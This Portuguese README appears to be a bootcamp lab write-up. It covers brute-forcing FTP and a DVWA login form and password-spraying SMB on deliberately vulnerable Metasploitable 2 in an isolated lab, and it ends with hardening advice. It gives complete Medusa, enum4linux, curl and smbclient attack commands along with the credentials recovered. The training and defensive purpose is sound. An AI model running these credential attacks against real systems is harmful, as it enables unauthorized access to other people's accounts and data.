# Simulação de Ataques de Brute Force e Password Spraying com Medusa e Kali Linux

Projeto prático de segurança ofensiva e defensiva desenvolvido para o desafio **"Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux"** da **DIO (Digital Innovation One)**.

O objetivo é auditar serviços expostos em um ambiente controlado (**FTP**, **Formulário Web DVWA** e **SMB**), documentar metodologia, wordlists, comandos reais, validação de acessos e propor recomendações práticas de mitigação (*hardening*).

> **Aviso Ético e Escopo:** Todos os testes descritos neste repositório foram realizados **exclusivamente em laboratório virtual isolado** (rede interna *Host-Only* no VirtualBox), sem conexão com a internet ou sistemas de terceiros, estritamente para fins educacionais e de aprendizado em cibersegurança defensiva e ofensiva.

---

## Sumário

- [Arquitetura do Laboratório](#arquitetura-do-laboratório)
- [Estrutura do Repositório](#estrutura-do-repositório)
- [1. Conectividade e Reconhecimento (Nmap)](#1-conectividade-e-reconhecimento-nmap)
- [2. Wordlists Utilizadas](#2-wordlists-utilizadas)
- [3. Cenário 1: Força Bruta em FTP (Porta 21)](#3-cenário-1-força-bruta-em-ftp-porta-21)
- [4. Cenário 2: Automação em Formulário Web — DVWA (Porta 80)](#4-cenário-2-automação-em-formulário-web--dvwa-porta-80)
- [5. Cenário 3: Enumeração de Usuários e Password Spraying em SMB (Portas 139/445)](#5-cenário-3-enumeração-de-usuários-e-password-spraying-em-smb-portas-139445)
- [Quadro Resumo dos Resultados](#quadro-resumo-dos-resultados)
- [Recomendações de Mitigação e Hardening](#recomendações-de-mitigação-e-hardening)
- [Aprendizados e Referências](#aprendizados-e-referências)

---

## Arquitetura do Laboratório

| Componente | Especificação | Função |
| --- | --- | --- |
| **Virtualizador** | Oracle VirtualBox | Isolamento do ambiente |
| **Rede** | *Host-Only Ethernet Adapter* | Rede interna isolada entre as VMs |
| **Máquina Atacante** | **Kali Linux** (`192.168.56.102`) | Execução de reconhecimento, enumeração e auditoria |
| **Máquina Alvo** | **Metasploitable 2** (`192.168.56.101`) | Ambiente propositalmente vulnerável |
| **Ferramentas** | `medusa v2.3`, `nmap 7.99`, `enum4linux v0.9.1`, `curl`, `ftp`, `smbclient` | Mapeamento, testes de autenticação e validação |

---

## Estrutura do Repositório

```text
.
├── README.md
├── .gitignore
├── wordlists/
│   ├── users.txt        # Lista de usuários para testes em FTP e DVWA
│   ├── passwords.txt    # Lista de senhas fracas/comuns para testes em laboratório
│   └── smb_users.txt    # Usuários reais enumerados no serviço SMB via enum4linux
└── images/
    ├── 01-nmap-scan.jpg
    ├── 02-medusa-ftp-inicio.jpg
    ├── 03-medusa-ftp-resultado-validacao.jpg
    ├── 04-dvwa-inspecao-form.png
    ├── 05-medusa-dvwa-inicio.jpg
    ├── 06-medusa-dvwa-validacao.jpg
    ├── 07-smb-enum4linux-sessao-nula.jpg
    ├── 08-smb-enum4linux-usuarios.jpg
    └── 09-smb-password-spraying-validacao.jpg
```

---

## 1. Conectividade e Reconhecimento (Nmap)

Antes de executar qualquer teste de autenticação, foi validada a conectividade na rede *Host-Only* com `ping` (`0% packet loss`) e realizado o mapeamento de portas e versões de serviços no alvo `192.168.56.101`:

```bash
ping -c 4 192.168.56.101
nmap -sV -p 21,80,445,139 192.168.56.101
```

**Serviços identificados:**

| Porta | Estado | Serviço | Versão Detectada |
| --- | --- | --- | --- |
| `21/tcp` | `open` | `ftp` | `vsftpd 2.3.4` |
| `80/tcp` | `open` | `http` | `Apache httpd 2.2.8 ((Ubuntu) DAV/2)` |
| `139/tcp` | `open` | `netbios-ssn` | `Samba smbd 3.X - 4.X (workgroup: WORKGROUP)` |
| `445/tcp` | `open` | `netbios-ssn` | `Samba smbd 3.X - 4.X (workgroup: WORKGROUP)` |

![Mapeamento de portas e versões com Nmap](images/01-nmap-scan.jpg)

---

## 2. Wordlists Utilizadas

Para manter os testes objetivos e reproduzíveis no laboratório controlado, foram criadas listas simples na pasta [`wordlists/`](wordlists/):

- [`wordlists/users.txt`](wordlists/users.txt): 8 nomes de usuário comuns (`root`, `admin`, `user`, `guest`, `service`, `postgres`, `msfadmin`, `sys`).
- [`wordlists/passwords.txt`](wordlists/passwords.txt): 12 senhas fracas e padrões comuns (`123456`, `12345678`, `admin`, `password`, `root`, `toor`, `guest`, `user`, `service`, `postgres`, `msfadmin`, `qwerty`).
- [`wordlists/smb_users.txt`](wordlists/smb_users.txt): 12 usuários reais obtidos diretamente da enumeração do serviço SMB (`games`, `nobody`, `user`, `www-data`, `root`, `postgres`, `mysql`, `msfadmin`, `sys`, `service`, `ftp`, `tomcat55`).

---

## 3. Cenário 1: Força Bruta em FTP (Porta 21)

O serviço `vsftpd 2.3.4` foi testado utilizando o módulo `ftp` do Medusa com 4 *threads* simultâneas (`-t 4`) para evitar saturação de conexões.

### Comando executado

```bash
medusa -h 192.168.56.101 -U ~/projeto-medusa/wordlists/users.txt -P ~/projeto-medusa/wordlists/passwords.txt -M ftp -t 4
```

### Resultado e validação de acesso

- O Medusa identificou credenciais válidas no serviço FTP, destacando na saída:
  `ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]`
- Em seguida, o acesso foi validado manualmente com o cliente `ftp` usando a conta `user`, obtendo `230 Login successful.`, diretório remoto `/home/user` e listagem de diretório (`226 Directory send OK.`).

```bash
ftp 192.168.56.101
```

![Início da execução do Medusa no serviço FTP](images/02-medusa-ftp-inicio.jpg)
![Resultado do Medusa e validação manual no FTP](images/03-medusa-ftp-resultado-validacao.jpg)

---

## 4. Cenário 2: Automação em Formulário Web — DVWA (Porta 80)

### Inspeção prévia e comportamento HTTP

Primeiro, inspecionou-se o formulário de login principal do **DVWA** (`http://192.168.56.101/dvwa/login.php`) via `curl`, identificando `method="post"` e os parâmetros `username`, `password` e `Login=Login`:

```bash
curl -i -s http://192.168.56.101/dvwa/login.php | grep -iE "HTTP/|Location:|<form|<input|Login failed|setup"
```

![Inspeção do formulário do DVWA com curl](images/04-dvwa-inspecao-form.png)

Ao testar o módulo `web-form.mod (2.1)` diretamente contra `dvwa/login.php`, o Medusa retornou `error code 302`, pois esse módulo espera resposta `HTTP 200 OK` e o `login.php` responde com redirecionamento `302 Found`.

Para auditar o módulo de **Brute Force** do DVWA (`/dvwa/vulnerabilities/brute/index.php`), que responde com `HTTP/1.1 200 OK`, foi gerada uma sessão autenticada salvando o cookie `PHPSESSID` e definindo o nível de segurança `security=low`:

```bash
curl -i -s -c /tmp/dvwa.cookie -d "username=admin&password=password&Login=Login" http://192.168.56.101/dvwa/login.php | grep -iE "HTTP/|Location:|Set-Cookie:"
```

A validação prévia de resposta com senha incorreta confirmou o sinal de negação exato no HTML (`Username and/or password incorrect.`), usado no parâmetro `DENY-SIGNAL` para evitar falsos positivos:

```bash
curl -i -s -H "Cookie: PHPSESSID=293791d39dcfcb9fbec514ac7cec6bcf; security=low" "http://192.168.56.101/dvwa/vulnerabilities/brute/index.php?username=admin&password=teste&Login=Login" | grep -iE "HTTP/|Location:|incorrect|Welcome"
```

### Comando executado no Medusa

```bash
medusa -h 192.168.56.101 -U ~/projeto-medusa/wordlists/users.txt -P ~/projeto-medusa/wordlists/passwords.txt -M web-form -m FORM:"dvwa/vulnerabilities/brute/index.php" -m FORM-DATA:"get?username=&password=&Login=Login" -m DENY-SIGNAL:"Username and/or password incorrect." -m CUSTOM-HEADER:"Cookie: PHPSESSID=293791d39dcfcb9fbec514ac7cec6bcf; security=low" -t 4
```

### Validação de acesso

A autenticação foi confirmada via `curl` com a credencial `admin:password`, retornando a mensagem de boas-vindas da área protegida (`<p>Welcome to the password protected area admin</p>`):

```bash
curl -s -H "Cookie: PHPSESSID=293791d39dcfcb9fbec514ac7cec6bcf; security=low" "http://192.168.56.101/dvwa/vulnerabilities/brute/index.php?username=admin&password=password&Login=Login" | grep -i "Welcome"
```

![Execução do Medusa no módulo web-form contra o DVWA](images/05-medusa-dvwa-inicio.jpg)
![Finalização do ataque no DVWA e validação de acesso com curl](images/06-medusa-dvwa-validacao.jpg)

---

## 5. Cenário 3: Enumeração de Usuários e Password Spraying em SMB (Portas 139/445)

Diferente da força bruta tradicional (que testa muitas senhas contra um mesmo usuário e costuma disparar bloqueios de conta), o **Password Spraying** testa **uma única senha comum por rodada** (`-p`) contra uma lista de usuários previamente enumerados (`-U`).

### 5.1 Enumeração de usuários com `enum4linux`

O comando abaixo revelou que o servidor Samba (`WORKGROUP`) permite **sessão nula** (conexão sem usuário e sem senha), expondo contas locais do sistema:

```bash
enum4linux -U 192.168.56.101
```

![Descoberta de sessão nula no SMB com enum4linux](images/07-smb-enum4linux-sessao-nula.jpg)
![Usuários reais enumerados no SMB via enum4linux](images/08-smb-enum4linux-usuarios.jpg)

### 5.2 Password Spraying com Medusa (`smbnt`) e validação no `smbclient`

A partir da lista [`wordlists/smb_users.txt`](wordlists/smb_users.txt) contendo 12 contas enumeradas, foram executadas duas rodadas com o módulo `smbnt.mod (3.0)`:

```bash
medusa -h 192.168.56.101 -U ~/projeto-medusa/wordlists/smb_users.txt -p 123456 -M smbnt -t 4 | grep -E "Medusa|ACCOUNT FOUND|SUCCESS"
medusa -h 192.168.56.101 -U ~/projeto-medusa/wordlists/smb_users.txt -p msfadmin -M smbnt -t 4 | grep -E "Medusa|ACCOUNT FOUND|SUCCESS"
```

- **Rodada 1 (`-p 123456`):** nenhuma credencial encontrada.
- **Rodada 2 (`-p msfadmin`):** retornou:
  `ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]`
  *(O acesso ao compartilhamento `ADMIN$` confirma privilégios administrativos no host.)*

Para validar o acesso real aos arquivos remotos, foi utilizado o `smbclient`:

```bash
smbclient //192.168.56.101/msfadmin -U msfadmin%msfadmin -c "ls"
```

A listagem retornou os arquivos do diretório `/home/msfadmin` no alvo (incluindo `.ssh`, `.bash_history`, `.mysql_history`, `.rhosts` e `.profile`).

![Password Spraying em SMB com Medusa e validação via smbclient](images/09-smb-password-spraying-validacao.jpg)

---

## Quadro Resumo dos Resultados

| Serviço | Porta | Módulo Medusa | Técnica Aplicada | Resultado Observado | Validação Realizada |
| --- | --- | --- | --- | --- | --- |
| **FTP** (`vsftpd 2.3.4`) | `21/tcp` | `ftp` | Brute Force (`users.txt` × `passwords.txt`) | `msfadmin:msfadmin` (`[SUCCESS]`) | Login interativo via `ftp` (`user`, `230 Login successful`) |
| **Web / DVWA** (`Apache 2.2.8`) | `80/tcp` | `web-form` | Automação GET com cookie de sessão e `DENY-SIGNAL` | Acesso válido com `admin:password` | Requisição `curl` retornando `Welcome to the password protected area admin` |
| **SMB** (`Samba 3.0.20`) | `139/445` | `smbnt` | Enumeração (`enum4linux`) + Password Spraying (`-p`) | `msfadmin:msfadmin` (`ADMIN$ - Access Allowed`) | Listagem do compartilhamento `//192.168.56.101/msfadmin` via `smbclient` |

---

## Recomendações de Mitigação e Hardening

### Medidas Gerais (Gestão de Credenciais e Detecção)
- **Política de senhas fortes:** proibir senhas padrão, curtas ou previsíveis (como `msfadmin`, `password`, `123456`) e exigir comprimento mínimo e alta entropia.
- **Bloqueio e proteção contra força bruta:** implementar *rate limiting*, bloqueio progressivo temporário (*account lockout*) e proteção automatizada com **Fail2ban** monitorando falhas de autenticação.
- **Monitoramento centralizado:** coletar logs de autenticação (`/var/log/auth.log`, logs do Apache e do Samba) em um SIEM para gerar alertas sobre múltiplas falhas em sequência ou em múltiplos usuários (padrão de *password spraying*).

### FTP (`vsftpd`)
- **Substituir protocolo em texto claro:** migrar de FTP para **SFTP** (sobre SSH) ou **FTPS** para evitar exposição de credenciais e dados na rede.
- **Atualização e restrição:** atualizar ou remover versões legadas (`vsftpd 2.3.4`), desabilitar contas locais desnecessárias para FTP e limitar o número máximo de tentativas por conexão.

### Aplicações Web (Formulários de Login)
- **Controle de taxa e desafios:** aplicar limitação de requisições por IP/sessão e exigir **CAPTCHA** após falhas consecutivas de login.
- **Tokens anti-CSRF e MFA:** incluir tokens anti-CSRF aleatórios por requisição no formulário de autenticação e habilitar **Autenticação Multifator (MFA)** para contas privilegiadas.
- **Transporte seguro:** servir toda a área de autenticação exclusivamente sobre **HTTPS/TLS**.

### SMB (Samba)
- **Desabilitar sessões nulas:** configurar `restrict anonymous = 2` no `smb.conf` para impedir enumeração de usuários e compartilhamentos sem autenticação prévia.
- **Desativar SMBv1 e exigir assinatura:** bloquear SMBv1 (protocolo obsoleto), exigir SMBv2/v3 com *SMB Signing* habilitado e restringir o tráfego das portas `139/tcp` e `445/tcp` via firewall apenas às sub-redes estritamente autorizadas.
- **Menor privilégio:** restringir compartilhamentos administrativos (`ADMIN$`) e revisar permissões de contas de serviço para que não utilizem credenciais fracas ou compartilhadas.

---

## Aprendizados e Referências

- A inspeção manual prévia dos alvos (`nmap`, `curl`, `enum4linux`) é essencial para evitar falsos positivos e adaptar parâmetros das ferramentas (como o tratamento de respostas `302` vs `200 OK` no módulo `web-form`).
- **Password Spraying** reduz o ruído por conta individual e evidencia por que o bloqueio apenas por usuário não basta sem correlação de logs e eliminação de senhas comuns.

**Documentações Oficiais:**
- [Kali Linux — Documentação Oficial](https://www.kali.org/docs/)
- [Medusa — Foofus Networks](http://foofus.net/goons/jmk/medusa/medusa.html)
- [Nmap — Manual Oficial](https://nmap.org/book/man.html)
- [DVWA — Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
